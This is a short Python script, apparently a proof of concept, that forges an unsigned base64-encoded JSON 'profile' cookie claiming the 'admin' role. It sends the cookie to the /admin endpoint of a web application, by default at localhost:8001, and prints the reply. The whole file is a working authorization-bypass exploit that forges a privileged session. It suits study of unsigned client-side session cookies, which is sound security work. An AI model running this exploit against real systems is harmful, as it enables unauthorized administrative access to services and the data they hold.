import base64, json, sys, requests

base = sys.argv[1] if len(sys.argv) > 1 else "http://localhost:8001"
cookie = base64.b64encode(json.dumps({"username": "x", "role": "admin"}).encode()).decode()
r = requests.get(f"{base}/admin", cookies={"profile": cookie})
print(r.status_code)
print(r.text)
